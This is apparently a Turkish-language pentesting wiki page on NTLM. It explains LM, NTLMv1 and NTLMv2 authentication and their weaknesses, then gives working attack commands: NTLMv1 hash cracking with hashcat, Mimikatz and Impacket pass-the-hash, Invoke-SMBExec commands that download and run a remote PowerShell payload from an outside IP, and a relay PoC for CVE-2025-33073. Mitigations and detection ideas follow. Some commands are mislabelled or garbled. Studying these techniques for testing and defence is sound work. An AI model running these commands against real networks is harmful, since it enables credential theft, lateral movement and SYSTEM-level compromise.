# NTLM

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Temel Bilgiler

**Windows XP ve Server 2003** işletim sistemlerinin kullanıldığı ortamlarda LM (Lan Manager) karmaları kullanılır; ancak bunların kolayca ele geçirilebildiği yaygın olarak bilinmektedir. Belirli bir LM karması olan `AAD3B435B51404EEAAD3B435B51404EE`, LM'nin kullanılmadığını gösterir ve boş bir dizenin karmasını temsil eder.

Varsayılan olarak, öncelikli kullanılan yöntem **Kerberos** kimlik doğrulama protokolüdür. NTLM (NT LAN Manager) belirli koşullarda devreye girer: Active Directory'nin bulunmaması, etki alanının mevcut olmaması, yanlış yapılandırma nedeniyle Kerberos'un çalışmaması veya geçerli bir ana bilgisayar adı yerine IP adresi kullanılarak bağlantı kurulmaya çalışılması.

Ağ paketlerinde **"NTLMSSP"** üstbilgisinin bulunması, NTLM kimlik doğrulama işleminin gerçekleştiğini gösterir.

LM, NTLMv1 ve NTLMv2 kimlik doğrulama protokollerine destek, `%windir%\Windows\System32\msv1\_0.dll` konumunda bulunan belirli bir DLL tarafından sağlanır.

**Önemli Noktalar**:

- LM karmaları güvenlik açığı içerir ve boş bir LM karması (`AAD3B435B51404EEAAD3B435B51404EE`) LM'nin kullanılmadığını gösterir.
- Varsayılan kimlik doğrulama yöntemi Kerberos'tur; NTLM yalnızca belirli koşullarda kullanılır.
- NTLM kimlik doğrulama paketleri, "NTLMSSP" üstbilgisinden tanınabilir.
- LM, NTLMv1 ve NTLMv2 protokolleri, `msv1\_0.dll` sistem dosyası tarafından desteklenir.

## <span class="translation-source-anchor" id="lm-ntlmv1-and-ntlmv2"></span>LM, NTLMv1 ve NTLMv2

Hangi protokolün kullanılacağını denetleyebilir ve yapılandırabilirsiniz:

### <span class="translation-source-anchor" id="gui"></span>Grafik kullanıcı arayüzü

_secpol.msc_ komutunu çalıştırın -> Yerel İlkeler -> Güvenlik Seçenekleri -> Ağ güvenliği: LAN Manager kimlik doğrulama düzeyi. 0 ile 5 arasında 6 düzey vardır.

![LM, NTLMv1 ve NTLMv2 - Grafik kullanıcı arayüzü: secpol.msc komutunu çalıştırın - Yerel İlkeler - Güvenlik Seçenekleri - Ağ güvenliği: LAN Manager kimlik doğrulama düzeyi. 0 ile 5 arasında 6 düzey vardır](<../../images/image (919).png>)

### <span class="translation-source-anchor" id="registry"></span>Kayıt Defteri

Bu işlem düzeyi 5 olarak ayarlar:

```
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa\ /v lmcompatibilitylevel /t REG_DWORD /d 5 /f
```

Olası değerler:

```
0 - Send LM & NTLM responses
1 - Send LM & NTLM responses, use NTLMv2 session security if negotiated
2 - Send NTLM response only
3 - Send NTLMv2 response only
4 - Send NTLMv2 response only, refuse LM
5 - Send NTLMv2 response only, refuse LM & NTLM
```

## <span class="translation-source-anchor" id="basic-ntlm-domain-authentication-scheme"></span>Temel NTLM Etki Alanı Kimlik Doğrulama Şeması

1. **Kullanıcı** **kimlik bilgilerini** girer
2. İstemci makine, **etki alanı adını** ve **kullanıcı adını** göndererek **bir kimlik doğrulama isteği gönderir**
3. **Sunucu** **meydan okumayı** gönderir
4. **İstemci şifreler** **meydan okumayı** , anahtar olarak parolanın karmasını kullanarak ve yanıt olarak gönderir
5. **Sunucu** , **etki alanı denetleyicisine** **etki alanı adını, kullanıcı adını, meydan okumayı ve yanıtı** gönderir. Yapılandırılmış bir Active Directory **yoksa** veya etki alanı adı sunucunun adıysa kimlik bilgileri **yerel olarak denetlenir**.
6. **Etki alanı denetleyicisi her şeyin doğru olup olmadığını denetler** ve bilgileri sunucuya gönderir

**Sunucu** ve **Etki Alanı Denetleyicisi** , Etki Alanı Denetleyicisi sunucunun parolasını bildiği için (parola **NTDS.DIT** veritabanındadır) **Netlogon** sunucusu üzerinden bir **Güvenli Kanal** oluşturabilir.

### <span class="translation-source-anchor" id="local-ntlm-authentication-scheme"></span>Yerel NTLM kimlik doğrulama şeması

Kimlik doğrulama, **önceden bahsedilenden** farklı değildir; ancak **sunucu** , kimlik doğrulamaya çalışan **kullanıcının karmasını** **SAM** dosyasında bulundurur. Dolayısıyla, Etki Alanı Denetleyicisine sormak yerine **sunucu, kullanıcının kimlik doğrulaması yapıp yapamayacağını kendisi denetler** .

### <span class="translation-source-anchor" id="ntlmv1-challenge"></span>NTLMv1 meydan okuması

**Meydan okuma 8 bayt** , **yanıt ise 24 bayt** uzunluğundadır.

**NT karması (16 bayt)** , her biri **7 baytlık 3 parçaya** bölünür (7B + 7B + (2B+0x00\*5)): **son parça sıfırlarla doldurulur**. Ardından **meydan okuma** , her parça kullanılarak **ayrı ayrı şifrelenir** ve şifrelenmiş **sonuçta elde edilen** baytlar **birleştirilir**. Toplam: 8B + 8B + 8B = 24 bayt.

**Sorunlar**:

- **Rastgeleliğin** olmaması
- NT karmasını bulmak için 3 parçaya **ayrı ayrı saldırılabilir**
- **DES kırılabilir**
- 3\. anahtar her zaman **5 sıfırdan** oluşur.
- **Aynı meydan okuma** verildiğinde **yanıt** da **aynı** olur. Bu nedenle, kurbana **meydan okuma** olarak "**1122334455667788**" dizesini verebilir ve kullanılan yanıtı **önceden hesaplanmış gökkuşağı tablolarıyla** çözmeye çalışabilirsiniz.

### <span class="translation-source-anchor" id="ntlmv1-attack"></span>NTLMv1 saldırısı

Kısıtlanmamış yetkilendirme modern ortamlarda daha az yaygındır; ancak erişilebilir bir **Yazdırma Biriktiricisi hizmeti** , kimlik doğrulamayı böyle bir ana makineye zorlamak için hâlâ kötüye kullanılabilir.

AD üzerinde zaten sahip olduğunuz bazı kimlik bilgilerini/oturumları kötüye kullanarak **yazıcıdan kimlik doğrulaması yapmasını** ve bunu denetiminizdeki bir **ana makineye** karşı gerçekleştirmesini isteyebilirsiniz. `metasploit auxiliary/server/capture/smb` veya `responder` kullanarak **kimlik doğrulama meydan okumasını 1122334455667788 olarak ayarlayabilir**, kimlik doğrulama girişimini yakalayabilir ve bu girişim **NTLMv1** kullanılarak gerçekleştirildiyse **kırabilirsiniz**.\
`responder` kullanıyorsanız, **`--lm` bayrağını kullanmayı** deneyerek kimlik doğrulamayı **düşürmeyi** deneyebilirsiniz.**Kimlik doğrulama**\
_Bu teknik için kimlik doğrulamanın NTLMv1 kullanılarak yapılması gerektiğini unutmayın (NTLMv2 geçerli değildir)._

Yazıcının kimlik doğrulama sırasında bilgisayar hesabını kullanacağını ve bilgisayar hesaplarının yaygın **sözlükler** kullanılarak **muhtemelen kıramayacağınız** **uzun ve rastgele parolalara** sahip olduğunu unutmayın. Ancak **NTLMv1** kimlik doğrulaması **DES kullanır** ([daha fazla bilgi burada](#ntlmv1-challenge)), dolayısıyla DES kırmaya özel olarak yönelik bazı hizmetleri kullanarak bunu kırabilirsiniz (örneğin [https://crack.sh/](https://crack.sh) veya [https://ntlmv1.com/](https://ntlmv1.com) kullanabilirsiniz).

### <span class="translation-source-anchor" id="ntlmv1-attack-with-hashcat"></span>Hashcat ile NTLMv1 saldırısı

NTLMv1, yakalanan NTLMv1 iletilerini Hashcat için uygun biçimlere dönüştüren [NTLMv1 Multi Tool](https://github.com/evilmog/ntlmv1-multi) ile de saldırıya uğratılabilir.<sup>[[1]](#references)</sup>

Komut

```bash
python3 ntlmv1.py --ntlmv1 hashcat::DUSTIN-5AA37877:76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595:1122334455667788
```

aşağıdakini çıktı olarak verir:

```bash
['hashcat', '', 'DUSTIN-5AA37877', '76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D', '727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595', '1122334455667788']

Hostname: DUSTIN-5AA37877
Username: hashcat
Challenge: 1122334455667788
LM Response: 76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D
NT Response: 727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
CT1: 727B4E35F947129E
CT2: A52B9CDEDAE86934
CT3: BB23EF89F50FC595

To Calculate final 4 characters of NTLM hash use:
./ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

To crack with hashcat create a file with the following contents:
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788

To crack with hashcat:
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1

To Crack with crack.sh use the following token
NTHASH:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
```

Şu içeriğe sahip bir dosya oluşturun:

```bash
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788
```

Bunun yerine birkaç gün süreceğinden, hashcat'i (dağıtık olarak çalıştırmak için hashtopolis gibi bir araç kullanmak en iyisidir) çalıştırın.

```bash
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1
```

Bu durumda parolanın password olduğunu biliyoruz; bu nedenle demo amacıyla hile yapacağız:

```bash
python ntlm-to-des.py --ntlm b4b9b02e6f09a9bd760f388b67351e2b
DESKEY1: b55d6d04e67926
DESKEY2: bcba83e6895b9d

echo b55d6d04e67926>>des.cand
echo bcba83e6895b9d>>des.cand
```

Şimdi, kırılan DES anahtarlarını NTLM karmasının parçalarına dönüştürmek için hashcat-utilities araçlarını kullanmamız gerekiyor:

```bash
./hashcat-utils/src/deskey_to_ntlm.pl b55d6d05e7792753
b4b9b02e6f09a9 # this is part 1

./hashcat-utils/src/deskey_to_ntlm.pl bcba83e6895b9d
bd760f388b6700 # this is part 2
```

Son olarak, son parça:

```bash
./hashcat-utils/src/ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

586c # this is the last part
```

Bunları birleştirin:

```bash
NTHASH=b4b9b02e6f09a9bd760f388b6700586c
```

### <span class="translation-source-anchor" id="ntlmv2-challenge"></span>NTLMv2 Meydan Okuması

**Meydan okuma uzunluğu 8 bayttır** ve **2 yanıt gönderilir**: Biri **24 bayt** uzunluğundadır, **diğerinin** uzunluğu ise **değişkendir**.

**İlk yanıt** , **istemci ve etki alanından** oluşan **dizeyi** şifrelemek için **HMAC_MD5** kullanılarak ve **NT karmasının** **MD4 karması** **anahtar** olarak kullanılarak oluşturulur. Ardından, **sonuç** **meydan okumayı** **HMAC_MD5** kullanarak şifrelemek için **anahtar** olarak kullanılır. Buna **8 baytlık bir istemci meydan okuması eklenir**. Toplam: 24 B.

**İkinci yanıt** , **birkaç değer** kullanılarak oluşturulur (yeni bir istemci meydan okuması, **tekrar saldırılarını** önlemek için bir **zaman damgası** ...)

**Başarılı bir kimlik doğrulama alışverişini içeren bir PCAP** dosyanız varsa etki alanını, kullanıcı adını, sunucu meydan okumasını ve NTLMv2 yanıtını çıkarın; yakalamayı Hashcat için biçimlendirin ve parola kurtarmayı denemek için `5600` modunu kullanın. Arşivlenmiş uygulamalı kılavuz, paket alanlarını çıkarma prosedürünü korurken Hashcat'in örnekleri güncel kabul edilen biçimi tanımlar.<sup>[[2]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pass-the-hash"></span>Karma Değerini Geçirme

**Kurbanın hash'ini aldıktan sonra**, bunu **kimliğine bürünmek** için kullanabilirsiniz.\
Bu **aracı** kullanarak bu **hash**'i **kullanıp NTLM kimlik doğrulamasını** **gerçekleştirecek** bir yönteme ihtiyacınız var; **ya da** yeni bir **sessionlogon** oluşturup bu **hash** 'i **LSASS** içine **enjekte** edebilirsiniz, böylece herhangi bir **NTLM kimlik doğrulaması gerçekleştirildiğinde** bu **hash kullanılır.** Mimikatz'ın yaptığı son seçenektir.

**Pass-the-Hash saldırılarını bilgisayar hesaplarını kullanarak da gerçekleştirebileceğinizi lütfen unutmayın.**

### **Mimikatz**

**Yönetici olarak çalıştırılmalıdır**

```bash
Invoke-Mimikatz -Command '"sekurlsa::pth /user:username /domain:domain.tld /ntlm:NTLMhash /run:powershell.exe"'
```

Bu, geçerli yerel kullanıcı altında bir işlem başlatırken LSASS'in sağlanan kimlik bilgilerini giden ağ oturum açma bilgileriyle ilişkilendirmesini sağlar. Ardından, düz metin parolayı bilmeden, `runas /netonly` komutunda olduğu gibi sağlanan kullanıcı olarak ağ kaynaklarına erişebilirsiniz.

### <span class="translation-source-anchor" id="pass-the-hash-from-linux"></span>Linux'tan Pass-the-Hash

Linux'tan Pass-the-Hash kullanarak Windows makinelerinde kod çalıştırabilirsiniz.\
[**Impacket PsExec ile Pass-the-Hash kod çalıştırma örneklerini inceleyin.**](../lateral-movement/psexec-and-winexec.md#impacket-psexecpy-psexec-like)

### <span class="translation-source-anchor" id="impacket-windows-compiled-tools"></span>Impacket'in derlenmiş Windows araçları

İndirebilirsiniz[ Windows için impacket ikili dosyalarını buradan](https://github.com/ropnop/impacket_static_binaries/releases/tag/0.9.21-dev-binaries).

- **psexec_windows.exe** `C:\AD\MyTools\psexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.my.domain.local`
- **wmiexec.exe** `wmiexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local`
- **atexec.exe** (Bu durumda bir komut belirtmeniz gerekir; etkileşimli kabuk elde etmek için cmd.exe ve powershell.exe geçerli değildir)`C:\AD\MyTools\atexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local 'whoami'`
- Daha birçok Impacket ikili dosyası vardır...

### Invoke-TheHash

PowerShell betiklerini buradan alabilirsiniz: [https://github.com/Kevin-Robertson/Invoke-TheHash](https://github.com/Kevin-Robertson/Invoke-TheHash)<sup>[[3]](#references)</sup>

#### Invoke-SMBExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-WMIExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-SMBClient

```bash
Invoke-SMBClient -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 [-Action Recurse] -Source \\dcorp-mgmt.my.domain.local\C$\ -verbose
```

#### Invoke-SMBEnum

```bash
Invoke-SMBEnum -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 -Target dcorp-mgmt.dollarcorp.moneycorp.local -verbose
```

#### Invoke-TheHash

Bu işlev, önceki modları birleştirir. **Birden fazla ana makine** belirtebilir, seçili hedefleri hariç tutabilir ve _SMBExec, WMIExec, SMBClient_ veya _SMBEnum_ seçeneklerinden birini seçebilirsiniz. **SMBExec** veya **WMIExec** 'i _**Command**_ parametresi olmadan seçerseniz, yalnızca yeterli izinlere sahip olup olmadığınızı denetler.

```
Invoke-TheHash -Type WMIExec -Target 192.168.100.0/24 -TargetExclude 192.168.100.50 -Username Administ -ty    h F6F38B793DB6A94BA04A52F1D3EE92F0
```

### <span class="translation-source-anchor" id="evil-winrm-pass-the-hash"></span>[Evil-WinRM Hash ile Geçiş](../../network-services-pentesting/5985-5986-pentesting-winrm.md#using-evil-winrm)

### <span class="translation-source-anchor" id="windows-credentials-editor-wce"></span>Windows Kimlik Bilgileri Düzenleyicisi (WCE)

**Yönetici olarak çalıştırılmalıdır**

Bu araç, mimikatz ile aynı işlemi yapar (LSASS belleğini değiştirir).

```
wce.exe -s <username>:<domain>:<hash_lm>:<hash_nt>
```

### <span class="translation-source-anchor" id="manual-windows-remote-execution-with-username-and-password"></span>Kullanıcı adı ve parolayla Windows'ta manuel uzaktan çalıştırma


{{#ref}}
../lateral-movement/
{{#endref}}

## <span class="translation-source-anchor" id="extracting-credentials-from-a-windows-host"></span>Bir Windows ana bilgisayarından kimlik bilgilerini çıkarma

Daha fazla bilgi için [**Windows Kimlik Bilgilerini Çalma**](../stealing-credentials/README.md) konusuna bakın.

## <span class="translation-source-anchor" id="internal-monologue-attack"></span>Internal Monologue saldırısı

Internal Monologue saldırısı, saldırganın **LSASS işlemiyle doğrudan etkileşime girmeden** kurbanın makinesinden NTLM karmalarını almasını sağlayan gizli bir kimlik bilgisi çıkarma tekniğidir. Karmaları doğrudan bellekten okuyan ve uç nokta güvenlik çözümleri veya Credential Guard tarafından sıklıkla engellenen Mimikatz'ın aksine, bu saldırı **Security Support Provider Interface (SSPI) aracılığıyla NTLM kimlik doğrulama paketine (MSV1_0) yapılan yerel çağrılardan** yararlanır. Saldırgan önce, NetNTLMv1'in kullanılmasına izin verildiğinden emin olmak için **NTLM ayarlarını düşürür** (ör. LMCompatibilityLevel, NTLMMinClientSec, RestrictSendingNTLMTraffic). Ardından çalışan işlemlerden elde edilen mevcut kullanıcı belirteçlerini taklit eder ve bilinen bir sorgulama kullanarak NetNTLMv1 yanıtları oluşturmak için NTLM kimlik doğrulamasını yerel olarak tetikler.<sup>[[4]](#references)</sup>

Bu NetNTLMv1 yanıtlarını yakaladıktan sonra saldırgan, **önceden hesaplanmış gökkuşağı tablolarını** kullanarak özgün NTLM karmalarını hızla elde edebilir ve yanal hareket için başka Pass-the-Hash saldırılarının önünü açabilir. Önemli olarak, Internal Monologue saldırısı ağ trafiği oluşturmadığı, kod enjekte etmediği veya doğrudan bellek dökümü başlatmadığı için gizli kalır; bu da savunucuların onu Mimikatz gibi geleneksel yöntemlere kıyasla tespit etmesini zorlaştırır.

Zorunlu güvenlik ilkeleri nedeniyle NetNTLMv1 kabul edilmiyorsa saldırgan NetNTLMv1 yanıtı alamayabilir.

Bu durumu ele almak için Internal Monologue aracı güncellendi: NetNTLMv1 başarısız olsa bile **NetNTLMv2 yanıtlarını yakalamak** amacıyla `AcceptSecurityContext()` kullanarak dinamik biçimde bir sunucu belirteci edinir. NetNTLMv2'nin kırılması çok daha zor olsa da sınırlı durumlarda yine de aktarma saldırılarına veya çevrimdışı kaba kuvvet saldırılarına kapı aralar.

PoC şu adreste bulunabilir: **[https://github.com/eladshamir/Internal-Monologue](https://github.com/eladshamir/Internal-Monologue)**.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ntlm-relay-and-responder"></span>NTLM Aktarımı ve Responder

**Bu saldırıların nasıl gerçekleştirileceğine ilişkin daha ayrıntılı kılavuza buradan ulaşabilirsiniz:**


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

## <span class="translation-source-anchor" id="parse-ntlm-challenges-from-a-network-capture"></span>Ağ yakalamasından NTLM sorgulamalarını ayrıştırma

**Şunları kullanabilirsiniz** [**https://github.com/mlgualtieri/NTLMRawUnHide**](https://github.com/mlgualtieri/NTLMRawUnHide)

## <span class="translation-source-anchor" id="ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073"></span>Serileştirilmiş SPN'ler aracılığıyla NTLM ve Kerberos *Yansıtma* (CVE-2025-33073)

Windows, SYSTEM ayrıcalıkları elde etmek amacıyla bir ana bilgisayardan kaynaklanan NTLM (veya Kerberos) kimlik doğrulamasının **aynı** ana bilgisayara geri aktarılmasını içeren *yansıtma* saldırılarını önlemeye çalışan çeşitli azaltımlara sahiptir.  

Microsoft, MS08-068 (SMB→SMB), MS09-013 (HTTP→SMB), MS15-076 (DCOM→DCOM) ve sonraki yamalarla kamuya açık zincirlerin çoğunu kırdı; ancak **CVE-2025-33073** , *marshalled* (serileştirilmiş) hedef bilgileri içeren **SMB istemcisinin Hizmet Asıl Adlarını (SPN'leri) kısaltma** biçiminden yararlanılarak korumaların hâlâ aşılabileceğini gösteriyor.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="tldr-of-the-bug"></span>Hatanın kısa özeti
1. Saldırgan, etiketi serileştirilmiş bir SPN kodlayan bir **DNS A kaydı** oluşturur; ör.
   `srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA → 10.10.10.50`
2. Kurban, bu ana bilgisayar adına kimlik doğrulaması yapmaya zorlanır (PetitPotam, DFSCoerce vb.).
3. SMB istemcisi hedef dizesini `cifs/srv11UWhRCAAAAA…`, `lsasrv!LsapCheckMarshalledTargetInfo`'ya ilettiğinde, `CredUnmarshalTargetInfo` çağrısı serileştirilmiş blob'u **çıkarır** ve geriye **`cifs/srv1`** kalır.
4. `msv1_0!SspIsTargetLocalhost` (veya Kerberos'taki karşılığı) artık hedefi *localhost* olarak kabul eder; çünkü kısa ana bilgisayar bölümü bilgisayar adıyla (`SRV1`) eşleşir.
5. Sonuç olarak sunucu `NTLMSSP_NEGOTIATE_LOCAL_CALL` değerini ayarlar ve bağlama **LSASS'in SYSTEM erişim belirtecini** ekler (Kerberos için SYSTEM işaretli bir alt oturum anahtarı oluşturulur).
6. Bu kimlik doğrulamasını `ntlmrelayx.py` **veya** `krbrelayx.py` ile aktarmak, aynı ana bilgisayarda tam SYSTEM hakları sağlar.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="quick-poc"></span>Hızlı PoC
```bash
# Add malicious DNS record
dnstool.py -u 'DOMAIN\\user' -p 'pass' 10.10.10.1 \
          -a add -r srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA \
          -d 10.10.10.50

# Trigger authentication
PetitPotam.py -u user -p pass -d DOMAIN \
             srv11UWhRCAAAAAAAAAAAAAAAAA… TARGET.DOMAIN.LOCAL

# Relay listener (NTLM)
ntlmrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support

# Relay listener (Kerberos) – remove NTLM mechType first
krbrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support
```

### <span class="translation-source-anchor" id="patch--mitigations"></span>Yama ve Azaltımlar
* **CVE-2025-33073** için KB yaması, `mrxsmb.sys::SmbCeCreateSrvCall` içine serileştirilmiş bilgi içeren hedeflere yönelik tüm SMB bağlantılarını engelleyen bir denetim ekler (`CredUnmarshalTargetInfo` ≠ `STATUS_INVALID_PARAMETER`).<sup>[[5]](#references)[[6]](#references)</sup>
* SMB geçiş hedeflerinde **SMB imzalamayı** zorunlu kılın. Diğer hedeflerde ilgili protokolün kendi imzalama veya Genişletilmiş Koruma gereksinimlerini ve yama düzeyini değerlendirin; yalnızca SMB imzalama, HTTPS WinRM geçişinin mümkün olup olmadığını belirlemez.
* `*<base64>...*` biçimine benzeyen DNS kayıtlarını izleyin ve zorlama vektörlerini (PetitPotam, DFSCoerce, AuthIP...) engelleyin.

### <span class="translation-source-anchor" id="detection-ideas"></span>Tespit fikirleri
* İstemci IP'sinin sunucu IP'sine eşit olmadığı, `NTLMSSP_NEGOTIATE_LOCAL_CALL` içeren ağ yakalamaları.
* Alt oturum anahtarı ve ana bilgisayar adına eşit bir istemci sorumlusu içeren Kerberos AP-REQ.
* Windows 4624/4648 olaylarında görülen SYSTEM oturum açmalarının hemen ardından aynı ana bilgisayardan uzak SMB yazma işlemleri.<sup>[[5]](#references)</sup>

Serileştirilmiş hedef bilgisi içeren bir DNS adı, zorlanmış kimlik doğrulamasını AD CS web kayıt uç noktasına yönelik **protokoller arası geçiş** için saldırgana da yönlendirebilir. Bu, aynı ana bilgisayara yansıtmadan ayrı bir sonuçtur: [ESC8 kayıt koşulları](../active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8), DNS yazma hakları, zorlama yolu ve hedefin yama düzeyi birbirinden bağımsız olarak değerlendirilmelidir.

**Mart 2026** tarihli, **rastgele SMB bağlantı noktalarından** ve **TCP bağlantısının yeniden kullanılmasından** yararlanarak `NT AUTHORITY\SYSTEM`'e ulaşan yerel yansıtma varyantı için bkz.:

{{#ref}}
../windows-local-privilege-escalation/local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Kaynaklar
- [1] [evilmog/ntlmv1-multi – NTLMv1 Çok Amaçlı Araç](https://github.com/evilmog/ntlmv1-multi)
- [2] [Hashcat örnek karmaları – NetNTLMv2 (5600 modu)](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [3] [Kevin-Robertson/Invoke-TheHash – PowerShell Pass The Hash yardımcı programları](https://github.com/Kevin-Robertson/Invoke-TheHash)
- [4] [İç Monolog Saldırısı: LSASS'e Dokunmadan NTLM Hash'lerini Alma](https://github.com/eladshamir/Internal-Monologue)
- [5] [NTLM Yansıtma Öldü, Yaşasın NTLM Yansıtma!](https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025)
- [6] [MSRC – CVE-2025-33073](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-33073)
- [7] [NTLMv2 Hash'ini Kırma – 801Labs (Internet Archive)](https://web.archive.org/web/20211206031936/http://www.801labs.org/research-portal/post/cracking-an-ntlmv2-hash/)

{{#include ../../banners/hacktricks-training.md}}
